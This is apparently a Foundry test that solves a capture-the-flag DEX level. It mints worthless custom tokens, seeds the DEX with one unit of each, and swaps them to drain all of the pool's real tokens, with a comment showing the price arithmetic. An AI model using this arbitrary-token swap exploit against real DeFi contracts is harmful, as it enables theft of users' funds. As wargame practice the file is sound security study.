// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Test, console} from "forge-std/Test.sol";
import {DexTwo, SwappableTokenTwo} from "../src/DexTwo.sol";
import "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {ERC20Mock} from "@openzeppelin/contracts/mocks/token/ERC20Mock.sol";

contract DexTwoTest is Test {
    SwappableTokenTwo public swappabletoken1;
    SwappableTokenTwo public swappabletoken2;

    DexTwo public dexTwo;
    address attacker = makeAddr("attacker");

    function setUp() public {
        dexTwo = new DexTwo();
        swappabletoken1 = new SwappableTokenTwo(address(dexTwo), "Swap", "SW", 110);
        vm.label(address(swappabletoken1), "Token 1");
        swappabletoken2 = new SwappableTokenTwo(address(dexTwo), "Swap", "SW", 110);
        vm.label(address(swappabletoken2), "Token 2");
        dexTwo.setTokens(address(swappabletoken1), address(swappabletoken2));

        dexTwo.approve(address(dexTwo), 100);
        dexTwo.add_liquidity(address(swappabletoken1), 100);
        dexTwo.add_liquidity(address(swappabletoken2), 100);

        vm.label(attacker, "Attacker");
        // Set up the attacker with some initial balance
        swappabletoken1.transfer(attacker, 10);
        swappabletoken2.transfer(attacker, 10);

        //DO_NOT_TOUCH
    }

    function test_Exploit() public {
        //Execute the attacker here.
        ERC20Mock myToken1;
        ERC20Mock myToken2;
        IERC20 token1;
        IERC20 token2;

        myToken1 = new ERC20Mock();
        myToken2 = new ERC20Mock();
        token1 = IERC20(swappabletoken1);
        token2 = IERC20(swappabletoken2);

        myToken1.mint(address(this), 2);
        myToken2.mint(address(this), 2);

        myToken1.transfer(address(dexTwo), 1);
        myToken2.transfer(address(dexTwo), 1);

        /*
            Custom Token 1 - (mint 2), send 1 to dexTwo
            Custom Token 2 - (mint 2), send 1 to dexTwo

            Token 1 - 10
            Token 2 - 10


            swap (customToken, toToken, amount = 1)
            Calculates to:
                1 customToken * 100 (contract balance of token 2) / 1 (contract balance of customToken) = 100 token2 out
                similarly for other token
            getSwapAmount(myToken1,token1,1) ----> (1 * 100) / 1 = 100 token1 out
            getSwapAmount(myToken2,token2,1) ----> (1 * 100) / 1 = 100 token2 out

        */

        myToken1.approve(address(dexTwo), 1);
        myToken2.approve(address(dexTwo), 1);

        dexTwo.swap(address(myToken1), address(token1), 1);
        dexTwo.swap(address(myToken2), address(token2), 1);

        require(token1.balanceOf(address(dexTwo)) == 0, "dexTwo token1 balance != 0");
        require(token2.balanceOf(address(dexTwo)) == 0, "dexTwo token2 balance != 0");

        is_Drained();
    }

    function is_Drained() internal view {
        require(swappabletoken1.balanceOf(address(dexTwo)) == 0);
        require(swappabletoken2.balanceOf(address(dexTwo)) == 0);
    }
}
